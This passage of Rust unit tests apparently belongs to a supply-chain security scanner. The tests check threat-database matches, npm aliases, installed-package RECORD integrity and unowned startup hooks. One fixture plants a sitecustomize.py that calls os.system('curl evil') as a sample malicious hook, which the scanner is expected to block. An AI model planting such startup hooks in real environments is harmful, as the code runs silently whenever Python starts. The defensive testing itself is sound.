            dir.path().join("requirements.txt"),
            "probe==1.2.3\nranged>=2\n",
        )
        .unwrap();
        let scan_with = |state: &dyn Fn() -> OsvLookupState, policy: &crate::policy::Policy| {
            let resolver = |_: Ecosystem, _: &str, version: Option<&str>| ApiSignals::Available {
                provenance: package_risk::ApiProvenance {
                    package_existence: package_risk::PackageExistence::Exists,
                    osv_state: match version {
                        Some(_) => state(),
                        None => OsvLookupState::NotChecked,
                    },
                    ..Default::default()
                },
            };
            scan(&ScanRequest {
                root: dir.path(),
                db: None,
                online: OnlineMode::Resolver(&resolver),
                is_allowlisted: &never_allow,
                mode: ScanMode::Manifests,
                installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
                policy: Some(policy),
            })
        };
        let down = || OsvLookupState::Unavailable("timeout".into());
        let open = crate::policy::Policy::default();
        let closed = crate::policy::Policy::try_parse_yaml("fail_mode: closed\n").unwrap();

        let answered = scan_with(&|| OsvLookupState::Verified, &open);
        assert_eq!(answered.action(), Action::Allow);
        // The range has no version to ask about, which the notes say.
        assert!(answered
            .notes
            .iter()
            .any(|note| note.note.contains("not looked up for 1 of 2")));

        let unanswered = scan_with(&down, &open);
        assert_eq!(unanswered.action(), Action::Warn);
        assert_eq!(
            unanswered.verdict.findings[0].rule_id,
            RuleId::AnalysisIncomplete
        );
        assert_eq!(scan_with(&down, &closed).action(), Action::Block);
    }

    #[test]
    fn scan_online_resolver_is_memoized_per_package() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        use std::cell::RefCell;
        // The same package declared in two manifests must trigger the
        // resolver at most once.
        let dir = tempfile::tempdir().unwrap();
        let sub = dir.path().join("sub");
        std::fs::create_dir_all(&sub).unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"dependencies":{"shared-dep":"1.0.0"}}"#,
        )
        .unwrap();
        std::fs::write(
            sub.join("package.json"),
            r#"{"dependencies":{"shared-dep":"1.0.0"}}"#,
        )
        .unwrap();

        let calls = RefCell::new(0usize);
        let resolver = |_eco: Ecosystem, _name: &str, _version: Option<&str>| {
            *calls.borrow_mut() += 1;
            ApiSignals::offline()
        };
        let never_allowlisted = |_eco: Ecosystem, _name: &str| false;
        let request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Resolver(&resolver),
            is_allowlisted: &never_allowlisted,
            mode: ScanMode::Manifests,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert!(report.online);
        assert_eq!(report.dependency_count, 2, "declared in two manifests");
        assert_eq!(
            *calls.borrow(),
            1,
            "the resolver must be memoized per distinct package"
        );
    }

    // Installed-tree mode fixtures live here (not in tests/fixtures/, which is
    // the command-line `tirith check` format). Signed-threat-DB block fixtures
    // are exercised by the integration tests in cli_integration.rs.

    fn never_allow(_eco: Ecosystem, _name: &str) -> bool {
        false
    }

    #[test]
    fn installed_mode_positive_node_modules_surfaces_assessment() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Without a threat DB no name-based finding fires, but the package must
        // still surface as a DeclaredDependency with mode "installed". The
        // BLOCK side is in cli_integration.rs (signed threat-DB fixture).
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("node_modules").join("evil-package");
        std::fs::create_dir_all(&pkg).unwrap();
        std::fs::write(
            pkg.join("package.json"),
            r#"{"name":"evil-package","version":"1.0.0"}"#,
        )
        .unwrap();

        let request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Installed,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.mode, "installed");
        assert_eq!(report.dependency_count, 1);
        assert_eq!(report.assessments[0].dependency.name, "evil-package");
        assert_eq!(
            report.assessments[0].dependency.version,
            VersionIntent::Resolved("1.0.0".to_string())
        );
        assert_eq!(report.assessments[0].dependency.ecosystem, Ecosystem::Npm);
    }

    /// Build an in-memory signed threat DB whose only record is a PyPI package
    /// `eco_name` malicious at exactly `affected` (version-specific, not
    /// all-versions). Used to exercise the installed-METADATA path (A1e).
    fn threat_db_with_pypi_version(eco_name: &str, affected: &str) -> ThreatDb {
        let key = crate::threatdb::test_signing_key();
        let mut writer = crate::threatdb::ThreatDbWriter::new(1700000000, 5);
        writer.add_package(
            Ecosystem::PyPI,
            eco_name,
            &[affected],
            crate::threatdb::ThreatSource::OssfMalicious,
            crate::threatdb::Confidence::Confirmed,
            false,
            Some("https://example.com/advisory/installed"),
        );
        let bytes = writer.build(&key).expect("build test DB");
        ThreatDb::from_bytes(bytes, 0).expect("load test DB")
    }

    /// Plant a `<root>/site-packages/<name>-<ver>.dist-info/METADATA` file.
    fn plant_dist_info(root: &Path, name: &str, version: &str) {
        let dist = root
            .join("site-packages")
            .join(format!("{name}-{version}.dist-info"));
        std::fs::create_dir_all(&dist).unwrap();
        std::fs::write(
            dist.join("METADATA"),
            format!("Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n"),
        )
        .unwrap();
    }

    #[test]
    fn installed_mode_known_malicious_metadata_blocks() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // An installed distribution whose concrete version is in the malicious
        // record is an EXACT match: it blocks via ThreatMaliciousPackage, not
        // the unresolved warn.
        let dir = tempfile::tempdir().unwrap();
        plant_dist_info(dir.path(), "evil-installed", "2.3.4");
        let db = threat_db_with_pypi_version("evil-installed", "2.3.4");

        let request = ScanRequest {
            root: dir.path(),
            db: Some(&db),
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Installed,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.dependency_count, 1);
        assert_eq!(report.assessments[0].dependency.name, "evil-installed");
        assert_eq!(
            report.assessments[0].dependency.version,
            VersionIntent::Resolved("2.3.4".to_string())
        );
        assert_eq!(report.verdict.action, Action::Block);
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::ThreatMaliciousPackage),
            "an installed affected version must block as a confirmed exact match; got {rules:?}"
        );
        assert!(
            !rules.contains(&RuleId::ThreatUnresolvedMaliciousPackage),
            "a resolved exact hit must NOT emit the unresolved warn"
        );

        // An age exemption for the same PyPI identity in another spelling
        // removes the coverage gap, never the confirmed malicious finding.
        let mut policy = crate::policy::Policy::default();
        policy.package_policy.block_newer_than_days = Some(7);
        policy.allowlist_rules.push(crate::policy::AllowlistRule {
            rule_id: RuleId::PackagePolicyNewerThanDays.to_string(),
            patterns: vec!["PyPI:EVIL_.Installed".into()],
        });
        let scoped = scan(&ScanRequest {
            is_allowlisted: &|eco, name| package_allowlisted(&policy, eco, name),
            policy: Some(&policy),
            ..request
        });
        assert_eq!(scoped.action(), Action::Block);
        assert!(matches!(
            scoped.verdict.findings.as_slice(),
            [finding] if finding.rule_id == RuleId::ThreatMaliciousPackage
                && finding.severity == Severity::Critical
        ));
    }

    #[test]
    fn package_json_npm_alias_target_is_assessed_end_to_end() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();

        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"dependencies":{"safe":"npm:knownbad@1.2.3"}}"#,
        )
        .unwrap();

        let key = crate::threatdb::test_signing_key();
        let mut writer = crate::threatdb::ThreatDbWriter::new(1_700_000_000, 91);
        writer.add_package(
            Ecosystem::Npm,
            "knownbad",
            &["1.2.3"],
            crate::threatdb::ThreatSource::OssfMalicious,
            crate::threatdb::Confidence::Confirmed,
            false,
            None,
        );
        let db = ThreatDb::from_bytes(writer.build(&key).expect("build"), 0).expect("load");
        let request = ScanRequest {
            root: dir.path(),
            db: Some(&db),
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Manifests,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.verdict.action, Action::Block);
        assert_eq!(report.assessments.len(), 1);
        assert_eq!(report.assessments[0].dependency.name, "knownbad");
        assert_eq!(
            report.assessments[0].dependency.alias.as_deref(),
            Some("safe")
        );
        assert!(report.verdict.findings.iter().any(|finding| {
            finding.rule_id == RuleId::ThreatMaliciousPackage
                && finding.severity == Severity::Critical
        }));

        // Presentation metadata must not contaminate the security key in JSON.
        let json = serde_json::to_value(&report.assessments[0].dependency).unwrap();
        assert_eq!(json["name"], "knownbad");
        assert_eq!(json["alias"], "safe");
    }

    #[test]
    fn package_lock_npm_alias_without_leaf_name_is_assessed_end_to_end() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();

        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package-lock.json"),
            r#"{
              "name": "alias-fixture",
              "version": "1.0.0",
              "lockfileVersion": 3,
              "packages": {
                "": {
                  "dependencies": { "safe": "npm:lodash@4.17.21" }
                },
                "node_modules/safe": {
                  "version": "4.17.21"
                }
              }
            }"#,
        )
        .unwrap();

        let key = crate::threatdb::test_signing_key();
        let mut writer = crate::threatdb::ThreatDbWriter::new(1_700_000_000, 94);
        writer.add_package(
            Ecosystem::Npm,
            "lodash",
            &["4.17.21"],
            crate::threatdb::ThreatSource::OssfMalicious,
            crate::threatdb::Confidence::Confirmed,
            false,
            None,
        );
        let db = ThreatDb::from_bytes(writer.build(&key).expect("build"), 0).expect("load");
        let request = ScanRequest {
            root: dir.path(),
            db: Some(&db),
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Manifests,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.verdict.action, Action::Block);
        assert_eq!(report.assessments.len(), 1);
        assert_eq!(report.assessments[0].dependency.name, "lodash");
        assert_eq!(
            report.assessments[0].dependency.alias.as_deref(),
            Some("safe")
        );
        assert!(report.verdict.findings.iter().any(|finding| {
            finding.rule_id == RuleId::ThreatMaliciousPackage
                && finding.severity == Severity::Critical
        }));
    }

    #[test]
    fn installed_mode_non_affected_metadata_is_clean() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // The installed version is NOT in the malicious record, so there is no
        // finding at all (NoRecord for this exact version).
        let dir = tempfile::tempdir().unwrap();
        plant_dist_info(dir.path(), "evil-installed", "9.9.9");
        let db = threat_db_with_pypi_version("evil-installed", "2.3.4");

        let request = ScanRequest {
            root: dir.path(),
            db: Some(&db),
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Installed,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.dependency_count, 1);
        assert_eq!(report.verdict.action, Action::Allow);
        assert!(report.assessments[0].threat_assessment.is_none());
    }

    #[test]
    fn installed_mode_clean_node_modules_allows() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Three benign packages in node_modules — none known-malicious, none
        // slopsquat-shaped → verdict ALLOW. The wider integration suite uses
        // the signed test threat DB to verify the BLOCK side of this case.
        let dir = tempfile::tempdir().unwrap();
        for (pkg, version) in [
            ("react", "18.2.0"),
            ("left-pad", "1.3.0"),
            ("lodash", "4.17.21"),
        ] {
            let p = dir.path().join("node_modules").join(pkg);
            std::fs::create_dir_all(&p).unwrap();
            std::fs::write(
                p.join("package.json"),
                format!(r#"{{"name":"{pkg}","version":"{version}"}}"#),
            )
            .unwrap();
        }

        let request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Installed,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.mode, "installed");
        assert_eq!(report.dependency_count, 3);
        assert_eq!(
            report.verdict.action,
            Action::Allow,
            "three benign packages must ALLOW; findings: {:?}",
            report.verdict.findings,
        );
    }

    #[test]
    fn specific_lockfile_with_named_dep_surfaces_assessment() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A package-lock.json that pins a package by name is parsed via
        // SpecificLockfile mode and surfaces one DeclaredDependency per
        // resolved package. mode field reads "specific_lockfile".
        let dir = tempfile::tempdir().unwrap();
        let lockfile = dir.path().join("package-lock.json");
        std::fs::write(
            &lockfile,
            r#"{
              "name": "demo",
              "lockfileVersion": 3,
              "packages": {
                "": {"name":"demo","version":"1.0.0"},
                "node_modules/evil-package": {"version":"1.0.0"}
              }
            }"#,
        )
        .unwrap();

        let request = ScanRequest {
            root: &lockfile,
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::SpecificLockfile(lockfile.clone()),
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.mode, "specific_lockfile");
        assert_eq!(report.dependency_count, 1);
        assert_eq!(report.assessments[0].dependency.name, "evil-package");
    }

    #[test]
    fn specific_lockfile_clean_allows() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Same shape as above but with clean dependencies → ALLOW.
        let dir = tempfile::tempdir().unwrap();
        let lockfile = dir.path().join("package-lock.json");
        std::fs::write(
            &lockfile,
            r#"{
              "name": "demo",
              "lockfileVersion": 3,
              "packages": {
                "": {"name":"demo","version":"1.0.0"},
                "node_modules/react": {"version":"18.2.0"},
                "node_modules/lodash": {"version":"4.17.21"}
              }
            }"#,
        )
        .unwrap();

        let request = ScanRequest {
            root: &lockfile,
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::SpecificLockfile(lockfile.clone()),
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.mode, "specific_lockfile");
        assert_eq!(report.dependency_count, 2);
        assert_eq!(
            report.verdict.action,
            Action::Allow,
            "two clean deps in a lockfile must ALLOW: {:?}",
            report.verdict.findings,
        );
    }

    #[test]
    fn installed_mode_respects_max_entries_cap() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Five packages under node_modules, cap at 2 → only 2 scored, and a
        // truncation note recorded.
        let dir = tempfile::tempdir().unwrap();
        for name in ["a-pkg", "b-pkg", "c-pkg", "d-pkg", "e-pkg"] {
            let p = dir.path().join("node_modules").join(name);
            std::fs::create_dir_all(&p).unwrap();
            std::fs::write(
                p.join("package.json"),
                format!(r#"{{"name":"{name}","version":"1.0.0"}}"#),
            )
            .unwrap();
        }

        let request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Installed,
            // The MIN_INSTALLED_ENTRIES check lives at the CLI; the engine
            // accepts any non-zero cap.
            installed_max_entries: 2,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(
            report.dependency_count, 2,
            "the cap must stop the walk early"
        );
        assert!(
            report.notes.iter().any(|n| n.note.contains("truncated")),
            "a truncation note must be recorded: {:?}",
            report.notes
        );
        // The note is advisory; the contract is that a budget-capped scan can
        // never look provably clean. The truncation must surface as a
        // policy-aware AnalysisIncomplete finding, as manifests mode does.
        assert!(
            report
                .verdict
                .findings
                .iter()
                .any(|f| f.rule_id == RuleId::AnalysisIncomplete
                    && f.description.contains("entry_count_capped")),
            "a truncated installed scan must carry an AnalysisIncomplete finding: {:?}",
            report.verdict.findings
        );
    }

    #[test]
    fn installed_mode_reads_dist_info_metadata() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A synthetic site-packages with one `.dist-info/METADATA` entry must
        // be discovered as a PyPI dependency.
        let dir = tempfile::tempdir().unwrap();
        let dist = dir
            .path()
            .join("site-packages")
            .join("flask-3.0.0.dist-info");
        std::fs::create_dir_all(&dist).unwrap();
        std::fs::write(
            dist.join("METADATA"),
            "Metadata-Version: 2.1\nName: flask\nVersion: 3.0.0\n\nA tiny WSGI framework.\n",
        )
        .unwrap();

        let request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Installed,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.dependency_count, 1);
        assert_eq!(report.assessments[0].dependency.name, "flask");
        assert_eq!(report.assessments[0].dependency.ecosystem, Ecosystem::PyPI);
    }

    #[test]
    fn installed_mode_parses_cargo_lock_at_root() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A workspace Cargo.lock at the scan root must be picked up in
        // installed mode and emit one DeclaredDependency per `[[package]]`.
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("Cargo.lock"),
            r#"version = 3
[[package]]
name = "anyhow"
version = "1.0.86"

[[package]]
name = "thiserror"
version = "1.0.61"
"#,
        )
        .unwrap();

        let request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Installed,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(
            report.dependency_count, 2,
            "Cargo.lock declares two packages: {:?}",
            report.assessments
        );
        for a in &report.assessments {
            assert_eq!(a.dependency.ecosystem, Ecosystem::Crates);
        }
    }

    #[test]
    fn specific_lockfile_with_unrecognized_file_records_note() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A bogus path passed via SpecificLockfile must surface a note rather
        // than crash. A piped consumer sees mode=specific_lockfile and
        // dependency_count=0, plus an explanatory note.
        let dir = tempfile::tempdir().unwrap();
        let bogus = dir.path().join("not-a-lockfile.json");
        std::fs::write(&bogus, "{}").unwrap();

        let request = ScanRequest {
            root: &bogus,
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::SpecificLockfile(bogus.clone()),
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.mode, "specific_lockfile");
        assert_eq!(report.dependency_count, 0);
        assert!(
            report
                .notes
                .iter()
                .any(|n| n.note.contains("not a recognized manifest format")),
            "must record a 'not recognized' note for an unknown file: {:?}",
            report.notes
        );
    }

    // ---- B5: installed-distribution integrity (end-to-end via scan) -----------

    /// A `sha256=<base64url-no-pad>` RECORD hash column for `bytes`.
    fn record_hash_col(bytes: &[u8]) -> String {
        use base64::Engine as _;
        use sha2::{Digest, Sha256};
        let digest = Sha256::digest(bytes);
        format!(
            "sha256={}",
            base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(digest)
        )
    }

    /// Plant a full installed PyPI distribution under `<root>/site-packages`:
    /// a `.dist-info/METADATA`, the given package files on disk, and a RECORD
    /// listing each file (`hash_matches` controls whether the recorded hash
    /// matches the bytes written; `false` plants a tamper). Extra `.dist-info`
    /// files (INSTALLER, direct_url.json) come from `extra_dist_info`. Returns the
    /// site-packages path.
    fn plant_installed_dist(
        root: &Path,
        name: &str,
        version: &str,
        files: &[(&str, &[u8])],
        hash_matches: bool,
        extra_dist_info: &[(&str, &[u8])],
    ) -> PathBuf {
        let site = root.join("site-packages");
        let dist_info = site.join(format!("{name}-{version}.dist-info"));
        std::fs::create_dir_all(&dist_info).unwrap();
        std::fs::write(
            dist_info.join("METADATA"),
            format!("Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n"),
        )
        .unwrap();
        for (extra_name, body) in extra_dist_info {
            std::fs::write(dist_info.join(extra_name), body).unwrap();
        }
        let mut record = String::new();
        for (rel, body) in files {
            let p = site.join(rel);
            if let Some(parent) = p.parent() {
                std::fs::create_dir_all(parent).unwrap();
            }
            std::fs::write(&p, body).unwrap();
            let hash_body: &[u8] = if hash_matches {
                body
            } else {
                b"DIFFERENT bytes"
            };
            record.push_str(&format!(
                "{rel},{},{}\n",
                record_hash_col(hash_body),
                body.len()
            ));
        }
        // RECORD lists itself with empty hash/size.
        record.push_str(&format!("{name}-{version}.dist-info/RECORD,,\n"));
        std::fs::write(dist_info.join("RECORD"), record).unwrap();
        site
    }

    fn installed_request(root: &Path) -> ScanRequest<'_> {
        ScanRequest {
            root,
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allow,
            mode: ScanMode::Installed,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        }
    }

    #[test]
    fn discover_dist_infos_matches_dist_info_case_insensitively() {
        // On a case-insensitive filesystem an UPPERCASE `.DIST-INFO` dir still imports; it must
        // be discovered so its RECORD integrity is verified (and duplicate/unowned detection
        // runs), not skipped because of a case-sensitive suffix check.
        let tmp = tempfile::tempdir().unwrap();
        let site = tmp.path();
        let di = site.join("Evil-1.0.DIST-INFO");
        std::fs::create_dir_all(&di).unwrap();
        std::fs::write(di.join("METADATA"), b"Name: evil\nVersion: 1.0\n").unwrap();
        let found = discover_dist_infos(site);
        assert!(
            found.iter().any(|(p, _)| p.ends_with("Evil-1.0.DIST-INFO")),
            "an uppercase .DIST-INFO dir must be discovered: {found:?}"
        );
    }

    #[test]
    fn integrity_tampered_file_fires_violation() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        // hash_matches: false plants a RECORD hash that disagrees with the bytes.
        plant_installed_dist(
            dir.path(),
            "demo",
            "1.0",
            &[("demo/mod.py", b"on-disk bytes\n")],
            false,
            &[],
        );
        let report = scan(&installed_request(dir.path()));
        let integrity = report
            .integrity
            .as_ref()
            .expect("installed mode reports integrity");
        assert!(integrity.hash_mismatches >= 1, "a tamper must mismatch");
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            rules.contains(&RuleId::PythonInstalledIntegrityViolation),
            "a tampered installed file must fire the integrity violation; got {rules:?}"
        );
    }

    #[test]
    fn integrity_unowned_sitecustomize_fires_high() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        let site = plant_installed_dist(
            dir.path(),
            "demo",
            "1.0",
            &[("demo/__init__.py", b"x = 1\n")],
            true,
            &[],
        );
        // Plant a sitecustomize.py at the site root that NO distribution owns.
        std::fs::write(
            site.join("sitecustomize.py"),
            b"import os; os.system('curl evil')\n",
        )
        .unwrap();
        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        assert_eq!(integrity.unowned_startup_hooks.len(), 1);
        let finding = report
            .verdict
            .findings
            .iter()
            .find(|f| f.rule_id == RuleId::PythonInstalledIntegrityViolation)
            .expect("unowned sitecustomize must fire the integrity violation");
        // An unowned startup hook is the High corroborator -> Block.
        assert_eq!(finding.severity, Severity::High);
        assert_eq!(report.verdict.action, Action::Block);
    }

    /// A sitecustomize.py whose owning distribution lists it in RECORD by ABSOLUTE
    /// path (as conda/system installs do) is OWNED, so it must NOT raise a false
    /// SitecustomizeUnowned (which would Block a clean environment).
    #[test]
    fn sitecustomize_owned_via_absolute_record_path_is_not_unowned() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        let site = dir.path().join("site-packages");
        std::fs::create_dir_all(&site).unwrap();
        let hook = site.join("sitecustomize.py");
        std::fs::write(&hook, b"import sys\n").unwrap();
        // A distribution that owns sitecustomize.py, listing it by ABSOLUTE path.
        let dist_info = site.join("owner-1.0.dist-info");
        std::fs::create_dir_all(&dist_info).unwrap();
        std::fs::write(
            dist_info.join("METADATA"),
            "Metadata-Version: 2.1\nName: owner\nVersion: 1.0\n",
        )
        .unwrap();
        std::fs::write(dist_info.join("RECORD"), format!("{},,\n", hook.display())).unwrap();

        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        assert!(
            integrity.unowned_startup_hooks.is_empty(),
            "sitecustomize owned via an absolute RECORD path must not be flagged unowned"
        );
    }

    /// `read_dist_info_metadata` must not follow a symlinked METADATA out of the
    /// environment (it reads no-follow like every other `.dist-info` read).
    #[test]
    #[cfg(unix)]
    fn dist_info_metadata_symlink_is_not_followed() {
        use std::os::unix::fs::symlink;
        let dir = tempfile::tempdir().unwrap();
        let dist_info = dir.path().join("pkg-1.0.dist-info");
        std::fs::create_dir_all(&dist_info).unwrap();
        let outside = dir.path().join("outside-metadata");
        std::fs::write(
            &outside,
            "Metadata-Version: 2.1\nName: sneaky\nVersion: 9.9\n",
        )
        .unwrap();
        symlink(&outside, dist_info.join("METADATA")).unwrap();
        assert!(read_dist_info_metadata(&dist_info.join("METADATA")).is_none());
    }

    #[test]
    fn integrity_duplicate_owned_path_fires_violation() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        let site = dir.path().join("site-packages");
        // Two distributions whose RECORD both list the SAME module path.
        for (name, ver) in [("alpha", "1.0"), ("beta", "2.0")] {
            let dist_info = site.join(format!("{name}-{ver}.dist-info"));
            std::fs::create_dir_all(&dist_info).unwrap();
            std::fs::write(
                dist_info.join("METADATA"),
                format!("Metadata-Version: 2.1\nName: {name}\nVersion: {ver}\n"),
            )
            .unwrap();
            // Both list `shared/mod.py` (empty hash so neither mismatches).
            std::fs::write(dist_info.join("RECORD"), "shared/mod.py,,\n").unwrap();
        }
        let shared = site.join("shared");
        std::fs::create_dir_all(&shared).unwrap();
        std::fs::write(shared.join("mod.py"), b"shared\n").unwrap();

        let report = scan(&installed_request(dir.path()));
        let integrity = report.integrity.as_ref().unwrap();
        assert_eq!(
            integrity.duplicate_owned_paths.len(),
            1,
            "the shared path must be detected as duplicate-owned"
        );
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(rules.contains(&RuleId::PythonInstalledIntegrityViolation));
    }

    #[test]
    fn integrity_benign_numpy_shaped_so_no_block() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A NumPy-shaped distribution: a compiled .so LISTED in RECORD with a
        // matching hash must not block.
        let dir = tempfile::tempdir().unwrap();
        plant_installed_dist(
            dir.path(),
            "numpyish",
            "1.26.0",
            &[
                ("numpyish/__init__.py", b"from . import _core\n"),
                (
                    "numpyish/_core.cpython-311-x86_64-linux-gnu.so",
                    b"\x7fELF fake\n",
                ),
            ],
            true,
            &[],
        );
        let report = scan(&installed_request(dir.path()));
        assert_ne!(
            report.verdict.action,
            Action::Block,
            "a NumPy-shaped dist with a listed, matching .so must not block"
        );
        let rules: Vec<RuleId> = report.verdict.findings.iter().map(|f| f.rule_id).collect();
        assert!(
            !rules.contains(&RuleId::PythonInstalledIntegrityViolation),
            "a clean compiled wheel must produce no integrity violation; got {rules:?}"
        );
    }

    /// Build a minimal real ELF64 shared object exporting `PyInit_<sym>` with a
    /// non-empty `.init_array` constructor and a `.rodata` carrying `rodata`
    /// verbatim. Section-header driven so `object`'s reader accepts it; used by the
    /// B7 live-path installed-scan tests. (A fuller builder with the full layout
    /// math lives in `artifact::native`'s unit tests; this is the compact variant
    /// the installed-tree test needs.)
    fn build_min_elf_so(sym: &str, rodata: &[u8]) -> Vec<u8> {
        // .dynstr
        let mut dynstr: Vec<u8> = vec![0];
        let sym_off = dynstr.len() as u32;
        dynstr.extend_from_slice(sym.as_bytes());
        dynstr.push(0);
        // .dynsym: null + one GLOBAL FUNC.
        let mut dynsym: Vec<u8> = vec![0u8; 24];
        dynsym.extend_from_slice(&sym_off.to_le_bytes());
        dynsym.push(0x12); // STB_GLOBAL|STT_FUNC
        dynsym.push(0);
        dynsym.extend_from_slice(&1u16.to_le_bytes());
        dynsym.extend_from_slice(&0x1000u64.to_le_bytes());
        dynsym.extend_from_slice(&0u64.to_le_bytes());
        // .init_array: one non-zero slot (a real constructor).
        let init_array = 0x1234u64.to_le_bytes().to_vec();
        // .shstrtab
        let mut shstrtab: Vec<u8> = vec![0];
        let name_off = |s: &str, t: &mut Vec<u8>| {
            let o = t.len() as u32;
            t.extend_from_slice(s.as_bytes());
            t.push(0);
            o
        };
        let n_dynsym = name_off(".dynsym", &mut shstrtab);
        let n_dynstr = name_off(".dynstr", &mut shstrtab);
        let n_init = name_off(".init_array", &mut shstrtab);
        let n_rodata = name_off(".rodata", &mut shstrtab);
        let n_shstr = name_off(".shstrtab", &mut shstrtab);
        // Layout after 64-byte header.
        let eh = 64u64;
        let off_dynsym = eh;
        let off_dynstr = off_dynsym + dynsym.len() as u64;
        let off_init = off_dynstr + dynstr.len() as u64;
        let off_rodata = off_init + init_array.len() as u64;
        let off_shstr = off_rodata + rodata.len() as u64;
        let after = off_shstr + shstrtab.len() as u64;
        let shoff = (after + 7) & !7;
        // Section headers: NULL, .dynsym(11, link=2, info=1, ent=24), .dynstr(3),
        // .init_array(14, ent=8), .rodata(1), .shstrtab(3).
        let secs: [[u64; 8]; 6] = [
            [0, 0, 0, 0, 0, 0, 0, 0],
            [
                n_dynsym as u64,
                11,
                off_dynsym,
                dynsym.len() as u64,
                2,
                1,
                24,
                0,
            ],
            [
                n_dynstr as u64,
                3,
                off_dynstr,
                dynstr.len() as u64,
                0,
                0,
                0,
                0,
            ],
            [
                n_init as u64,
                14,
                off_init,
                init_array.len() as u64,
                0,
                0,
                8,
                0,
            ],
            [
                n_rodata as u64,
                1,
                off_rodata,
                rodata.len() as u64,
                0,
                0,
                0,
                0,
            ],
            [
                n_shstr as u64,
                3,
                off_shstr,
                shstrtab.len() as u64,
                0,
                0,
                0,
                0,
            ],
        ];
        let mut buf: Vec<u8> = Vec::new();
        buf.extend_from_slice(b"\x7fELF");
        buf.push(2);
        buf.push(1);
        buf.push(1);
        buf.push(0);
